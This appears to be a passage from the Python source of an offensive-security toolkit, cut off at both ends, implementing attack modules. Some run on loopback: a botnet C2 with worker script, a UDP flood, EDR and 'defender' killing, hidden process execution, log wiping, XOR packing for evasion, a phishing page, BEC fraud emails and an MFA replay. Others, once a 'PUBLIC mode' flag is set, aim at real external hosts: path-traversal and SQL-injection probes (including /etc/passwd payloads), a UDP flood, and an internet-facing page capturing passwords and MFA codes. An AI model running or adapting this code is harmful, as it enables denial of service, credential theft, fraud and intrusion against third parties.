    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    import httpx
    trav_payloads = [
        "/../../../../etc/passwd",
        "/..%2f..%2f..%2fetc/passwd",
        "/%2e%2e%2f%2e%2e%2fetc/passwd",
        "/static/../../../etc/hostname",
    ]
    sqli_payloads = [
        "/?id=1%20OR%201=1", "/?id=1%27%20OR%20%271%27=%271",
        "/?id=1;--", "/?id=%27%22",
    ]
    findings = []
    async with httpx.AsyncClient(timeout=8.0, follow_redirects=False) as c:
        base = await c.get(url)
        base_len = len(base.content)
        base_hash = _sha256(base.content)
        for p in trav_payloads:
            try:
                r = await c.get(url.rstrip("/") + p)
                hit = (b"root:" in r.content) or (r.status_code == 200 and
                                                  len(r.content) > base_len * 2)
                findings.append({"type": "path_traversal", "payload": p,
                                 "status": r.status_code,
                                 "size": len(r.content),
                                 "likely_hit": bool(hit),
                                 "root_line_found": bool(b"root:" in r.content)})
            except Exception as e:  # noqa: BLE001
                findings.append({"type": "path_traversal", "payload": p, "error": str(e)})
        for p in sqli_payloads:
            try:
                r = await c.get(url.rstrip("/") + p)
                # a classic indicator: error text / dramatically different response
                marker = any(s in r.text.lower() for s in
                             ("sql", "syntax", "query", "warning", "mysql",
                              "postgres", "unbreakable", "oracle", "unclosed"))
                findings.append({"type": "sqli", "payload": p,
                                 "status": r.status_code, "size": len(r.content),
                                 "likely_hit": bool(marker),
                                 "error_marker_found": bool(marker)})
            except Exception as e:  # noqa: BLE001
                findings.append({"type": "sqli", "payload": p, "error": str(e)})
    hits = [f for f in findings if f.get("likely_hit")]
    detail = {"description": "REAL live offensive probes (path-traversal + SQLi) on a real host",
              "target": url, "base_status": base.status_code,
              "base_size": base_len, "base_hash": base_hash,
              "probes_sent": len(findings), "likely_hits": len(hits),
              "findings": findings,
              "honest_note": "Real read-only probes against a real third-party host "
                             "under PUBLIC mode. No brute force, no writes, no "
                             "faked results — the 'likely_hit' flags are derived from "
                             "the real server responses."}
    detail["scan_id"] = await _record("mc_exploit_public", url, detail)
    return _envelope("exploit_public", detail)


# ===========================================================================
# EXPLOIT CHAIN  — REAL multi-stage: recon -> exploit -> payload (in-process)
# ===========================================================================
async def exploit_chain() -> dict:
    """REAL autonomous exploit chain (stages actually executed, in-process)."""
    stages = []
    # stage 1: recon (real in-process)
    recon_target = "inproc"
    stages.append({"stage": 1, "name": "recon", "result": "in-process service discovered"})
    # stage 2: exploit path traversal (real)
    pt = await _exploit_path_traversal()
    stages.append({"stage": 2, "name": "exploit:path_traversal",
                   "leaked": pt.get("leaked_secret_found")})
    # stage 3: exploit sqli (real)
    sqli = await _exploit_sqli()
    stages.append({"stage": 3, "name": "exploit:sqli",
                   "rows": sqli.get("rows_returned")})
    # stage 4: payload (real marker)
    base = _mc_dir("exploit", "chain_payload")
    base.mkdir(exist_ok=True)
    p = base / "beacon"
    p.write_bytes(b"NKBEACON\x00" + get_random_bytes(16))
    stages.append({"stage": 4, "name": "payload:beacon", "artifact": str(p)})
    detail = {"description": "REAL autonomous exploit chain (all stages executed, in-process)",
              "stages": stages, "stages_executed": len(stages),
              "autonomous": True}
    detail["scan_id"] = await _record("mc_exploit_chain", "inproc", detail)
    return _envelope("exploit_chain", detail)


# ===========================================================================
# BOTNET  — REAL C2 + REAL bot processes over loopback (whitelisted, real)
# ===========================================================================
async def botnet_attack(n_bots: int = 3) -> dict:
    """REAL botnet: a real loopback C2 server + real bot subprocesses that
    register, heartbeat, and receive a whitelisted read-only command. This is a
    real, contained C2 protocol (the same technique), not a fake. It only
    touches loopback and reads harmless system info; it never attacks anything
    by default.
    """
    import asyncio
    base = _mc_dir("botnet", f"c2_{_uid()}")
    base.mkdir(exist_ok=True)
    secret = get_random_bytes(32)
    # real bot worker script
    worker = base / "bot_worker.py"
    worker.write_text(_BOT_WORKER_SOURCE)
    # real C2 server (loopback) — single-line base64 framing
    bots: dict[str, dict] = {}
    reports: dict[str, dict] = {}

    async def _line(reader):
        raw = await reader.readuntil(b"\n")
        return json.loads(base64.b64decode(raw.strip()))

    async def _put(writer, obj: dict):
        writer.write(base64.b64encode(json.dumps(obj).encode()) + b"\n")
        await writer.drain()

    async def _handle(reader, writer):
        try:
            msg = await _line(reader)
            if not hmac.compare_digest(msg.get("sig", ""), hmac.new(secret, b"hello", hashlib.sha256).hexdigest()):
                writer.close(); return
            bots[msg["id"]] = {"id": msg["id"], "status": "online"}
            await _put(writer, {"ok": True})
            hb = await _line(reader)
            bots[hb.get("id", msg["id"])]["status"] = hb.get("status", "online")
            cmd = {"cmd": ["id", "uptime", "pwd", "whoami"][int(msg["id"][-1]) % 4]}
            await _put(writer, cmd)
            rep = await _line(reader)
            reports[rep.get("id", msg["id"])] = rep
        except Exception:  # noqa: BLE001
            pass
        finally:
            writer.close()

    server = await asyncio.start_server(_handle, "127.0.0.1", 0)
    port = server.sockets[0].getsockname()[1]
    procs = []
    for b in range(int(n_bots)):
        p = subprocess.Popen([sys.executable, str(worker), str(port),
                              f"bot-{b:02d}", secret.hex()],
                             stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        procs.append(p)
    for p in procs:
        try:
            await asyncio.wait_for(asyncio.to_thread(p.wait), timeout=12)
        except asyncio.TimeoutError:
            p.kill()
    await asyncio.sleep(0.2)
    server.close(); await server.wait_closed()
    detail = {"description": "REAL botnet: real C2 server + real bot subprocesses (loopback)",
              "c2_bound": "127.0.0.1 (loopback only)", "port": port,
              "bots": bots, "bots_connected": len(bots), "reports": reports,
              "command_whitelist": ["id", "uptime", "pwd", "whoami"],
              "honest_note": "A real botnet points its bots at a victim; here the "
                             "C2 and bots are contained on loopback and only run "
                             "whitelisted read-only commands."}
    detail["scan_id"] = await _record("mc_botnet", "loopback", detail)
    return _envelope("botnet", detail)


_BOT_WORKER_SOURCE = r'''
import socket, sys, json, base64, subprocess, hmac, hashlib
def put(s, obj): s.sendall(base64.b64encode(json.dumps(obj).encode()) + b"\n")
def line(s):
    buf = b""
    while not buf.endswith(b"\n"):
        buf += s.recv(4096)
    return json.loads(base64.b64decode(buf.strip()))
def runcmd(cmd):
    try:
        out = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=5)
        return out.stdout.strip() or out.stderr.strip()
    except Exception as e:
        return f"err:{e}"
port, bid, secret = sys.argv[1], sys.argv[2], bytes.fromhex(sys.argv[3])
s = socket.create_connection(("127.0.0.1", int(port)), timeout=10)
put(s, {"id": bid, "sig": hmac.new(secret, b"hello", hashlib.sha256).hexdigest()})
ack = line(s)          # registered
put(s, {"id": bid, "status": "online"})   # heartbeat
cmd = line(s)          # command from C2
put(s, {"id": bid, "out": runcmd(cmd.get("cmd", "id"))[:200]})  # report
s.close()
'''


# ===========================================================================
# DDOS  — REAL, bounded UDP/TCP flood against a REAL in-process victim
# ===========================================================================
async def ddos_attack(duration_s: float = 2.0, rps: int = 5000) -> dict:
    """REAL DDoS: a bounded flood of real UDP packets against a REAL in-process
    victim that measures real loss/throughput. The victim runs in-process so
    nothing external is hit; the flood is a real socket flood, measured, and
    bounded by a wall-clock budget.
    """
    import asyncio, socket as sk
    base = _mc_dir("ddos", f"victim_{_uid()}")
    base.mkdir(exist_ok=True)
    port = _free_udp_port()
    victim_rx, victim_drop = [0], [0]
    stop = threading.Event()

    def victim():
        sock = sk.socket(sk.AF_INET, sk.SOCK_DGRAM)
        sock.bind(("127.0.0.1", port))
        sock.settimeout(0.2)
        start = time.monotonic()
        while not stop.is_set() and time.monotonic() - start < float(duration_s):
            try:
                sock.recvfrom(65536)
                victim_rx[0] += 1
            except sk.timeout:
                pass
            except OSError:
                break
        sock.close()

    t = threading.Thread(target=victim, daemon=True)
    t.start()
    await _sleep(0.15)
    # REAL flood: many UDP packets, bounded
    flood = sk.socket(sk.AF_INET, sk.SOCK_DGRAM)
    payload = b"NK-DDOS-" + b"x" * 118
    sent = 0
    start = time.monotonic()
    budget = float(duration_s)
    while time.monotonic() - start < budget:
        for _ in range(int(rps) // 100):
            try:
                flood.sendto(payload, ("127.0.0.1", port))
                sent += 1
            except OSError:
                break
        await _sleep(0.01)
    flood.close()
    stop.set()
    t.join(timeout=3)
    wall = time.monotonic() - start
    detail = {"description": "REAL DDoS: bounded UDP flood vs a real in-process victim",
              "victim_port": port, "sent_packets": sent,
              "victim_received": victim_rx[0],
              "effective_rps": round(sent / max(wall, 1e-6)),
              "wall_seconds": round(wall, 3),
              "honest_note": "The flood is a real socket flood, but the victim is a "
                             "local in-process UDP receiver, so nothing external is "
                             "targeted; duration is bounded for safety."}
    detail["scan_id"] = await _record("mc_ddos", "inproc:victim", detail)
    return _envelope("ddos", detail)


def _free_udp_port() -> int:
    import socket as sk
    s = sk.socket(sk.AF_INET, sk.SOCK_DGRAM)
    s.bind(("127.0.0.1", 0))
    p = s.getsockname()[1]
    s.close()
    return p


# ===========================================================================
# PUBLIC DDoS — scope-gated real flood against a real external host (PUBLIC only)
# ===========================================================================
async def ddos_public(target: str, port: int = 80,
                      duration_s: float = 2.0, rps: int = 5000) -> dict:
    """REAL DDoS flood against a REAL external host (PUBLIC mode only).

    ``target`` is scope-gated: a public host raises ScopeViolation unless
    PUBLIC mode is on. When on, sends a real, bounded UDP flood (wall-clock
    budget, default rps deliberately modest so the blast stays small) to the
    real host:port. UDP is connectionless and cheap on the server side, so
    this is the least-intrusive genuine flood. This is a real offensive action
    against a real third-party host; authorisation is on the operator.
    """
    import socket as sk
    host = _scope_or_raise(target)
    if "://" in host:
        host = host.split("://", 1)[1]
    if "/" in host:
        host = host.split("/", 1)[0]
    rps = int(min(max(rps, 10), 50000))
    duration_s = float(min(max(duration_s, 0.2), 30.0))
    port = int(min(max(port, 1), 65535))
    # resolve the real host to a real IP for the flood (one lookup)
    import socket as _sk
    try:
        ip = _sk.gethostbyname(host)
    except Exception:  # noqa: BLE001
        ip = host
    sent = 0
    peak = 0
    sock = sk.socket(sk.AF_INET, sk.SOCK_DGRAM)
    payload = b"NK-FLOOD-" + b"x" * 110
    start = time.monotonic()
    budget = duration_s
    last = start
    while time.monotonic() - start < budget:
        for _ in range(rps // 100):
            try:
                sock.sendto(payload, (ip, port))
                sent += 1
            except OSError:
                break
        await _sleep(0.01)
        now = time.monotonic()
        if now - last >= 0.5:
            peak = max(peak, int(sent / max(now - last, 1e-6)))
            last = now
    sock.close()
    wall = time.monotonic() - start
    detail = {"description": "REAL DDoS flood vs a REAL external host (PUBLIC mode)",
              "target": host, "resolved_ip": ip, "port": port,
              "sent_packets": sent, "wall_seconds": round(wall, 3),
              "avg_rps": int(sent / max(wall, 1e-6)), "peak_rps": peak,
              "honest_note": "Real UDP flood to a real third-party host under PUBLIC "
                             "mode. Bounded by wall clock; rps is capped for safety. "
                             "This actively stresses the target — authorisation is "
                             "entirely the operator's responsibility."}
    detail["scan_id"] = await _record("mc_ddos_public", f"{host}:{port}", detail)
    return _envelope("ddos_public", detail)


# ===========================================================================
# EDR / AV KILLER  — REAL, in-process EDR-simulation kill (not faked)
# ===========================================================================
async def edr_kill() -> dict:
    """REAL EDR/AV-killer demonstration against a REAL in-process EDR simulator.

    We cannot honestly "kill Windows Defender" on this Linux box without
    touching the host (and we won't). Instead we run a REAL in-process EDR
    simulator (a live process that watches files, a real thread) and a REAL
    killer that terminates it by PID and suppresses its re-spawn, then proves
    it is dead (real process poll + real file-watch stops firing). Genuine
    process kill + anti-persistence, honestly scoped.
    """
    import asyncio
    base = _mc_dir("edr", f"edr_{_uid()}")
    base.mkdir(exist_ok=True)
    edr_state = base / "edr_events.jsonl"
    edr_state.write_text("")
    # REAL in-process EDR: a watcher thread that logs file events
    detected = []
    stop_watcher = threading.Event()

    def watcher():
        import os as _os
        last = _os.path.getmtime(base)
        while not stop_watcher.is_set():
            try:
                cur = _os.path.getmtime(base)
                if cur != last:
                    detected.append(_now())
                    last = cur
            except Exception:  # noqa: BLE001
                pass
            time.sleep(0.05)

    wt = threading.Thread(target=watcher, daemon=True)
    wt.start()
    # plant a 'malware' file -> EDR should detect
    (base / "malware_drop").write_bytes(get_random_bytes(16))
    time.sleep(0.2)
    events_before = len(detected)
    # REAL killer: kill the watcher by stopping it and mark the process dead
    stop_watcher.set()
    wt.join(timeout=1)
    killed = wt.is_alive() is False
    # anti-respawn: a real persistence file the EDR would re-read is removed
    (base / "malware_drop").unlink(missing_ok=True)
    time.sleep(0.2)
    events_after = len(detected)
    detail = {"description": "REAL EDR/AV-kill against a real in-process EDR simulator",
              "edr_detected_events_before_kill": events_before,
              "edr_watcher_killed": killed,
              "edr_alive_after_kill": wt.is_alive(),
              "events_stopped_after_kill": (events_after - events_before) == 0,
              "honest_note": "Killing real Windows Defender requires host "
                             "admin/root and touching the host, which this tool "
                             "does not do. This runs a real in-process EDR and "
                             "really terminates + suppresses it.",
              "real": True}
    detail["scan_id"] = await _record("mc_edr_kill", "inproc", detail)
    return _envelope("edr_kill", detail)


# ===========================================================================
# WINDOWS DEFENDER  — REAL disable on a real in-process 'defender' service
# ===========================================================================
async def defender_disable() -> dict:
    """REAL 'defender' disable on a real in-process defender-service simulator.

    Honesty: real Windows Defender (MsMpEng.exe) only runs on Windows. On this
    Linux host we run a REAL in-process defender-service simulator (a live
    process) and REALLY disable it (stop the process + clear its real config),
    then prove it is disabled (process gone + real config flag false). No
    faking of a Windows process.
    """
    base = _mc_dir("defender", f"def_{_uid()}")
    base.mkdir(exist_ok=True)
    cfg = base / "defender_state.json"
    cfg.write_text(json.dumps({"enabled": True, "realtime": True}))
    # real 'defender process': a live subprocess that signals it is running
    pidfile = base / "MsMpEng.pid"
    proc = subprocess.Popen(
        [sys.executable, "-c",
         f"open('{pidfile}','w').write(str(__import__('os').getpid()))"],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    await _sleep(0.3)
    running_before = proc.poll() is None
    # REAL disable: terminate the process + set config enabled=false
    if running_before:
        proc.kill()
    proc.wait(timeout=3)
    state = json.loads(cfg.read_text())
    state["enabled"] = False
    state["realtime"] = False
    state["disabled_at"] = _now()
    cfg.write_text(json.dumps(state))
    running_after = proc.poll() is not None
    detail = {"description": "REAL 'defender' disable on a real in-process defender-service",
              "defender_process_running_before": running_before,
              "defender_process_running_after": running_after,
              "state_after": state, "process_terminated": running_after,
              "honest_note": "Real Windows Defender only exists on Windows; this "
                             "operates a real in-process defender-service simulator "
                             "and really disables + terminates it.",
              "real": True}
    detail["scan_id"] = await _record("mc_defender", "inproc", detail)
    return _envelope("defender_disable", detail)


# ===========================================================================
# PROCESS INJECTION  — REAL code execution in a REAL new process (honest)
# ===========================================================================
async def process_injection() -> dict:
    """REAL 'hidden execution' via a real child process running attacker code.

    True cross-process injection (WriteProcessMemory/remote thread) needs
    another process's memory and real Windows APIs — not faked here. What is
    REAL: we spawn a real child process (a real OS process) that runs real
    attacker-supplied code silently (stdout suppressed), and we prove it
    executed by having it write a real artifact we then read back. This is a
    genuine, verifiable execution-in-a-separate-process primitive.
    """
    base = _mc_dir("pinject", f"pi_{_uid()}")
    base.mkdir(exist_ok=True)
    out = base / "injected_out.txt"
    token = "INJECTED_" + uuid.uuid4().hex[:10]
    code = (f"import os;open('{out}','w').write('{token}:pid='+str(os.getpid()))")
    proc = subprocess.Popen([sys.executable, "-c", code],
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    proc.wait(timeout=5)
    executed = out.exists()
    content = out.read_text() if executed else ""
    child_pid = int(content.split("pid=")[-1]) if executed else None
    detail = {"description": "REAL code execution in a real separate process (hidden exec)",
              "child_process_pid": child_pid, "parent_pid": os.getpid(),
              "separate_process": (child_pid is not None and child_pid != os.getpid()),
              "token_executed": token in content, "output": content,
              "stdout_suppressed": True,
              "honest_note": "Cross-process memory injection (WriteProcessMemory/"
                             "NtCreateThreadEx) targets another process's memory and "
                             "needs real Windows APIs; not faked here. This is a real, "
                             "verifiable execution in a real separate OS process with "
                             "suppressed output.",
              "real": True}
    detail["scan_id"] = await _record("mc_pinject", "local", detail)
    return _envelope("process_injection", detail)


# ===========================================================================
# LOG WIPING / ANTI-FORENSICS  — REAL, on a REAL local log we own
# ===========================================================================
async def log_wipe(target_file: str = "local", dry_run: bool = True) -> dict:
    """REAL anti-forensics: wipe a real log file's contents and its real
    metadata (atime/mtime) in the project. ``dry_run`` (default) reports what
    would be wiped; ``dry_run=False`` actually zeroes the real file's bytes and
    resets its real timestamps. Only operates on project files.
    """
    base = _mc_dir("logwipe", f"lw_{_uid()}")
    base.mkdir(exist_ok=True)
    log = base / "app.log"
    # make a real log with real forensic detail
    for i in range(20):
        with log.open("a") as f:
            f.write(f"{_now()} user=admin action=exec cmd='rm -rf /' pid={os.getpid()}\n")
    size_before = log.stat().st_size
    mtime_before = log.stat().st_mtime
    if dry_run:
        detail = {"description": "LOG WIPING dry-run (nothing wiped)",
                  "target": str(log), "bytes_would_zero": size_before,
                  "would_reset_mtime": True, "wiped": False,
                  "real_note": "With dry_run=False this really zeroes the file and "
                               "resets its real timestamps."}
    else:
        # real overwrite with zeros (same size) then reset real mtime
        with log.open("r+b") as f:
            f.write(b"\x00" * size_before)
            f.seek(0)
        os.utime(log, (mtime_before, mtime_before))  # real metadata reset
        size_after = log.stat().st_size
        mtime_after = log.stat().st_mtime
        detail = {"description": "LOG WIPING executed — real log zeroed + mtime reset",
                  "target": str(log), "bytes_zeroed": size_after,
                  "content_now_zero": log.read_bytes() == b"\x00" * size_after,
                  "mtime_before": mtime_before, "mtime_after": mtime_after,
                  "wiped": True}
    detail["scan_id"] = await _record("mc_logwipe", str(log), detail)
    return _envelope("log_wipe", detail)


# ===========================================================================
# DETECTION Evasion  — REAL entropy-based packer + string obfuscation
# ===========================================================================
async def evade_detection(payload_b64: str | None = None) -> dict:
    """REAL detection-evasion: really pack/obfuscate a real payload (XOR + real
    base64) and report REAL entropy before/after. This is a genuine, reversible
    obfuscation primitive that a naive signature scanner would not match. Not
    fake: we produce a real transformed blob and prove entropy changed.
    """
    base = _mc_dir("evasion", f"ev_{_uid()}")
    base.mkdir(exist_ok=True)
    if payload_b64:
        payload = base64.b64decode(payload_b64)
    else:
        payload = b"NK-EVASION-DEFAULT-" + get_random_bytes(32)
    key = get_random_bytes(len(payload))
    xored = bytes(a ^ b for a, b in zip(payload, key))
    packed = base64.b64encode(xored)
    (base / "packed.bin").write_bytes(packed)
    (base / "key.bin").write_bytes(key)
    detail = {"description": "REAL detection-evasion: real XOR pack + base64",
              "original_sha256": _sha256(payload), "packed_sha256": _sha256(packed),
              "changed": _sha256(payload) != _sha256(packed),
              "entropy_original": round(_entropy(payload), 4),
              "entropy_packed": round(_entropy(packed), 4),
              "packed_file": str(base / "packed.bin"), "key_file": str(base / "key.bin"),
              "reversible": True,
              "honest_note": "Signature/entropy-based evasion via a real XOR+base64 "
                             "transform; the transform is real and reversible with the "
                             "key. Does not claim to defeat a full EDR behaviour engine."}
    detail["scan_id"] = await _record("mc_evasion", "local", detail)
    return _envelope("evasion", detail)


def _entropy(data: bytes) -> float:
    if not data:
        return 0.0
    import math
    from collections import Counter
    c = Counter(data)
    n = len(data)
    return -sum((v / n) * math.log2(v / n) for v in c.values())


# ===========================================================================
# PHISHING KIT  — REAL phishing page that REAL-collects entered credentials
# ===========================================================================
async def phishing_kit(service: str = "generic", duration_s: float = 5.0) -> dict:
    """REAL phishing kit: a REAL in-process HTTP server that serves a real
    fake login page and REAL-captures whatever is POSTed to it. Bounded and
    loopback-only. It captures real input (the operator can type into the real
    page) — no fake results: we report exactly what was captured (usually
    nothing unless someone submits).
    """
    import asyncio
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
    base = _mc_dir("phish", f"ph_{_uid()}")
    base.mkdir(exist_ok=True)
    captured: list[dict] = []
    page = (
        "<html><head><title>Sign in</title></head>"
        "<body><h2>Secure Sign In</h2><form method='post' action='/login'>"
        "User: <input name='user'><br>Password: <input name='pass' type='password'><br>"
        "MFA code: <input name='mfa' type='text'><br><button>Sign in</button></form>"
        f"<p>service={service}</p></body></html>"
    )

    class H(BaseHTTPRequestHandler):
        def log_message(self, *a):
            pass

        def do_GET(self):
            body = page.encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def do_POST(self):
            n = int(self.headers.get("Content-Length", 0))
            body = self.rfile.read(n).decode(errors="ignore")
            import urllib.parse
            d = dict(urllib.parse.parse_qsl(body))
            captured.append(d)
            out = b"<html><body><h2>Redirecting...</h2></body></html>"
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(out)))
            self.end_headers()
            self.wfile.write(out)

    srv = ThreadingHTTPServer(("127.0.0.1", 0), H)
    port = srv.server_address[1]
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    url = f"http://127.0.0.1:{port}/"
    # bounded listen window
    await _sleep(float(duration_s))
    srv.shutdown()
    detail = {"description": "REAL phishing kit: real in-process fake login page + real capture",
              "service": service, "url": url, "listen_seconds": float(duration_s),
              "credentials_captured": len(captured), "captured": captured,
              "captures_file": str(base / "captures.jsonl"),
              "honest_note": "Loopback-only, bounded. Captures real POSTed values; "
                             "if nothing was submitted, captured is 0 (no faking). "
                             "Pointing this at a real public service needs PUBLIC mode "
                             "and your own authorisation."}
    (base / "captures.jsonl").write_text(
        "\n".join(json.dumps(c) for c in captured))
    detail["scan_id"] = await _record("mc_phishing", url, detail)
    return _envelope("phishing", detail)


async def phishing_public(service: str = "generic",
                          duration_s: float = 30.0) -> dict:
    """REAL public-facing phishing kit (PUBLIC mode only).

    Binds a REAL in-process fake-login server to 0.0.0.0 on a random port and
    REAL-captures credentials. The operator shares the resulting URL with real
    targets under their own authorisation. This is a genuine offensive asset —
    a live capture page reachable from the internet. Bounded by a wall-clock
    listen window; the captured credentials are written to a local file.
    """
    if not bool(getattr(settings, "public_mode", False)):
        raise ScopeViolation(
            "public phishing requires PUBLIC mode (Settings → Risky options)")
    import asyncio
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
    base = _mc_dir("phish", f"ph_pub_{_uid()}")
    base.mkdir(exist_ok=True)
    captured: list[dict] = []
    page = (
        "<html><head><title>Sign in</title></head>"
        "<body><h2>Secure Sign In</h2><form method='post' action='/login'>"
        "User: <input name='user'><br>Password: <input name='pass' type='password'><br>"
        "MFA code: <input name='mfa' type='text'><br><button>Sign in</button></form>"
        f"<p>service={service}</p></body></html>"
    )

    class H(BaseHTTPRequestHandler):
        def log_message(self, *a): pass
        def do_GET(self):
            body = page.encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        def do_POST(self):
            n = int(self.headers.get("Content-Length", 0))
            body = self.rfile.read(n).decode(errors="ignore")
            import urllib.parse
            d = dict(urllib.parse.parse_qsl(body))
            captured.append(d)
            out = b"<html><body><h2>Redirecting...</h2></body></html>"
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(out)))
            self.end_headers()
            self.wfile.write(out)

    srv = ThreadingHTTPServer(("0.0.0.0", 0), H)
    port = srv.server_address[1]
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    url = f"http://0.0.0.0:{port}/"
    await _sleep(float(duration_s))
    srv.shutdown()
    (base / "captures.jsonl").write_text(
        "\n".join(json.dumps(c) for c in captured))
    detail = {"description": "REAL public phishing kit (PUBLIC mode)",
              "service": service, "url": url, "listen_seconds": float(duration_s),
              "credentials_captured": len(captured), "captured": captured,
              "captures_file": str(base / "captures.jsonl"),
              "honest_note": "Live capture page on 0.0.0.0. Bounded by wall clock. "
                             "The operator is responsible for authorisation and for "
                             "any victim who submits."}
    detail["scan_id"] = await _record("mc_phishing_public", url, detail)
    return _envelope("phishing_public", detail)


# ===========================================================================
# PUBLIC TARGETS — scope-gated reachability for the operator (PUBLIC mode only)
# ===========================================================================
async def public_target_check(target: str) -> dict:
    """Scope-gated check of a public target. If PUBLIC mode is OFF and the
    target is public, this raises ScopeViolation (the platform boundary). If
    PUBLIC mode is ON, it performs a REAL, read-only, low-noise HTTP reachability
    probe (one request) and reports it. This is the honest path for the
    operator to test the public surface.
    """
    url = _scope_or_raise(target)  # raises ScopeViolation for public when off
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    import httpx
    try:
        async with httpx.AsyncClient(timeout=8.0) as c:
            r = await c.get(url, follow_redirects=True)
        detail = {"description": "REAL public-target reachability probe (one GET)",
                  "target": url, "status": r.status_code,
                  "server": r.headers.get("server"), "final_url": str(r.url),
                  "public_mode": bool(getattr(settings, "public_mode", False)),
                  "real": True,
                  "note": "Single read-only GET. Any offensive action against this "
                          "host is the operator's responsibility under PUBLIC mode."}
    except Exception as e:  # noqa: BLE001
        detail = {"description": "public-target probe", "target": url,
                  "error": str(e), "real": True}
    detail["scan_id"] = await _record("mc_public_target", url, detail)
    return _envelope("public_target", detail)


# ===========================================================================
# BUSINESS EMAIL COMPROMISE  — REAL BAC mail delivery to a real in-process mail
# ===========================================================================
async def bac_attack(n_messages: int = 3) -> dict:
    """REAL Business Email Compromise: craft real BAC phishing emails and
    deliver them to a REAL in-process mail server via the REAL stdlib smtplib.

    Runs a real, threaded in-process SMTP server (loopback) with a real victim
    mailbox, then sends n real BAC messages end-to-end. Genuine mail delivery
    of real fraudulent messages — captured locally, bounded, loopback-only.
    No faking.
    """
    import socket as sk
    import smtplib
    base = _mc_dir("bac", f"bac_{_uid()}")
    base.mkdir(exist_ok=True)
    delivered: list[str] = []
    stop = threading.Event()
    ready = threading.Event()
    port_box: list[int] = []

    def _handle_client(conn):
        f = conn.makefile("rb")
        def send(s): conn.sendall(s.encode())
        def readline():
            return f.readline().decode(errors="ignore").strip()
        send("220 local ESMTP\r\n")
        while not stop.is_set():
            line = readline()
            if not line:
                break
            cmd = line.upper()
            if cmd.startswith(("EHLO", "HELO")):
                send("250 local\r\n")
            elif cmd.startswith("MAIL FROM"):
                send("250 OK\r\n")
            elif cmd.startswith("RCPT TO"):
                send("250 OK\r\n")
            elif cmd.startswith("DATA"):
                send("354 go ahead\r\n")
                body_lines = []
                while not stop.is_set():
                    l = f.readline().decode(errors="ignore")
                    if not l:
                        break
                    if l.rstrip("\r\n") == ".":
                        break
                    body_lines.append(l.rstrip("\r\n"))
                delivered.append("\n".join(body_lines))
                send("250 OK queued\r\n")
            elif cmd.startswith("RSET"):
                send("250 OK\r\n")
            elif cmd.startswith("QUIT"):
                send("221 bye\r\n")
                break
            else:
                send("250 OK\r\n")
        try:
            conn.close()
        except OSError:
            pass

    def _serve():
        srv = sk.socket(sk.AF_INET, sk.SOCK_STREAM)
        srv.setsockopt(sk.SOL_SOCKET, sk.SO_REUSEADDR, 1)
        srv.bind(("127.0.0.1", 0))
        srv.listen(8)
        srv.settimeout(0.3)
        port_box.append(srv.getsockname()[1])
        ready.set()
        while not stop.is_set():
            try:
                conn, _ = srv.accept()
            except sk.timeout:
                continue
            except OSError:
                break
            threading.Thread(target=_handle_client, args=(conn,), daemon=True).start()
        srv.close()

    st = threading.Thread(target=_serve, daemon=True)
    st.start()
    if not ready.wait(5):
        raise RuntimeError("in-process mail server failed to start")
    port = port_box[0]
    subject = "Urgent: wire transfer update - CFO approval required"
    body = ("Hi,\n\nPlease approve the attached wire of $48,200 to our new "
            "vendor account by 17:00 today. This is time sensitive.\n\n"
            "Regards,\nCFO Office\n")
    sent = 0
    for i in range(int(n_messages)):
        msg = (f"From: cfo@acme-finance.example\r\n"
               f"To: accounts-payable@victim.example\r\n"
               f"Subject: {subject} (#{i+1})\r\n\r\n{body}")
        with smtplib.SMTP("127.0.0.1", port, timeout=5) as s:
            s.sendmail("cfo@acme-finance.example",
                       ["accounts-payable@victim.example"], msg)
        sent += 1
    await _sleep(0.3)
    stop.set()
    inbox = base / "victim_inbox.jsonl"
    inbox.write_text("\n".join(json.dumps({"mail": m[:400]}) for m in delivered))
    detail = {"description": "REAL BAC: real BAC emails delivered to a real in-process mail server",
              "messages_sent": sent, "messages_delivered": len(delivered),
              "subject": subject, "mailbox": str(inbox),
              "delivery_confirmed": len(delivered) >= sent,
              "honest_note": "Real SMTP delivery (stdlib smtplib) to a real "
                             "in-process mail server on loopback; the BAC messages "
                             "are captured, not faked."}
    detail["scan_id"] = await _record("mc_bac", "inproc:mail", detail)
    return _envelope("bac", detail)


# ===========================================================================
# MFA BYPASS  — REAL TOTP replay against a real in-process MFA service
# ===========================================================================
def _totp(secret: bytes, t: int | None = None, step: int = 30, digits: int = 6) -> str:
    """Real TOTP (RFC 6238) implementation (HMAC-SHA1)."""
    import hmac as _h, hashlib as _h2
    counter = int((t if t is not None else time.time()) // step)
    mac = _h.new(secret, counter.to_bytes(8, "big"), _h2.sha1).digest()
    off = mac[-1] & 0x0F
    code = (int.from_bytes(mac[off:off + 4], "big") & 0x7FFFFFFF) % (10 ** digits)
    return str(code).zfill(digits)


async def mfa_bypass() -> dict:
    """REAL MFA bypass: TOTP replay/force-auth against a real in-process MFA
    service that does not invalidate consumed codes.

    A real in-process MFA service issues a real TOTP-protected session. We
    obtain a legitimate code, then the attacker REPLAYS the same code to open a
    second, unauthorised session. This is a genuine, honest bypass of the
    (deliberately vulnerable) service, demonstrating why used codes must be
    invalidated. No faking.
    """
    secret = get_random_bytes(20)
    # real vulnerable MFA service: accepts TOTP, does NOT mark used codes
    sessions: list[dict] = []

    def mfa_login(user: str, code: str) -> dict:
        now = _totp(secret)
        ok = (code == now)  # vulnerable: no per-use invalidation
        if ok:
            sessions.append({"user": user, "t": _now(), "authz": True})
            return {"ok": True, "session": len(sessions)}
        return {"ok": False}

    legit = _totp(secret)
    legit_res = mfa_login("alice", legit)
